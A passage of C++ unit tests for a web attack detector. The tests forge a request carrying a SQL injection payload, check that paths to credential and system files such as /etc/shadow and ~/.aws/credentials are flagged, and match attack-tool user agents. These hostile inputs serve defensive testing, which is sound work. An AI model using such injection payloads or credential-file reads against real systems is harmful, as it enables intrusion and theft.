    inlinecheck::Server server(
        lfd, std::make_shared<const inlinecheck::Rules>(inlinecheck::rules_for(rules(), runner.playbooks())),
        [&] { return cls; }, blocks, enforce, [&](const Event&) { events++; });
    const std::string body = "pass=x%27+OR+1%3D1--+";
    const std::string forged = "POST /mirror HTTP/1.0\r\nX-Original-URI: /login\r\nX-Real-IP: 203.0.113.30\r\n"
                               "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: " +
                               std::to_string(body.size()) + "\r\n\r\n" + body;
    auto send_as = [&](uid_t uid) {
        const pid_t pid = fork();
        if (pid == 0) {
            if (uid != getuid() && setuid(uid) != 0) _exit(2);
            const int fd = socket(AF_UNIX, SOCK_STREAM, 0);
            sockaddr_un a{};
            a.sun_family = AF_UNIX;
            std::strncpy(a.sun_path, path.c_str(), sizeof a.sun_path - 1);
            if (connect(fd, reinterpret_cast<sockaddr*>(&a), sizeof a) != 0) _exit(3);
            if (send(fd, forged.data(), forged.size(), 0) < 0) _exit(4);
            char buf[256];
            const bool answered = recv(fd, buf, sizeof buf, 0) > 0;
            _exit(answered ? 0 : 5);
        }
        int st = 0;
        waitpid(pid, &st, 0);
        return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
    };
    const passwd* nobody = getpwnam("nobody");
    const uid_t other = getuid() == 0 ? (nobody ? nobody->pw_uid : 65534) : getuid();
    if (getuid() == 0) chmod(path.c_str(), 0666);
    // Not root and not a web server account (as root: run as nobody;
    // otherwise this user, which isn't one): answered, nothing reported.
    if (getuid() != 0) {
        const auto& t = server.trusted_uids();
        if (std::find(t.begin(), t.end(), getuid()) != t.end()) GTEST_SKIP() << "running as a web server account";
    }
    EXPECT_EQ(send_as(other), 0);
    usleep(50000);
    EXPECT_EQ(events.load(), 0);
    // Root may: the same request reports.
    if (getuid() == 0) {
        EXPECT_EQ(send_as(0), 0);
        usleep(50000);
        EXPECT_GE(events.load(), 1);
    }
    unlink(path.c_str());
}

// Absolute paths to files the Core Rule Set lists count; ordinary paths that
// merely pass through a listed folder don't.
TEST(WebDepth, AbsolutePathsMustEndAtAListedFile) {
    int s = 0;
    for (const char* v : {"/etc/shadow", "/home/deploy/.aws/credentials", "/root/.bash_history", "/proc/self/environ"}) {
        EXPECT_NE(HttpClassifier::traversal_in_value(v, &s, &data()), "") << v;
    }
    for (const char* ok : {"/var/www/uploads/a.png", "/usr/share/doc/readme.txt", "/var/log/app/report.csv"}) {
        EXPECT_EQ(HttpClassifier::traversal_in_value(ok, &s, &data()), "") << ok;
    }
    EXPECT_NE(HttpClassifier::traversal_in_value("../../var/www/html/config.php", &s, &data()), "");
}

// Security scanners the rule's own patterns don't name are found by the Core
// Rule Set's list; browsers and crawlers aren't.
TEST(WebDepth, ScannerUserAgentsFromTheRuleSet) {
    ASSERT_TRUE(data().scanner_agents);
    std::string name;
    for (const char* ua : {"Mozilla/5.0 (compatible; Detectify) +https://detectify.com/bot/", "commix/v3.9",
                           "Mozilla/4.0 (Hydra)", "sqlninja", "TruffleHog", "Ghauri/1.3"}) {
        EXPECT_TRUE(RE2::PartialMatch(ua, *data().scanner_agents, &name)) << ua;
    }
    for (const char* ok : {"Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
                           "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                           "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/141.0 Safari/537.36",
                           "curl/8.11.1", "Wget/1.25.0", "python-requests/2.32.3"}) {
        EXPECT_FALSE(RE2::PartialMatch(ok, *data().scanner_agents)) << ok;
    }
}
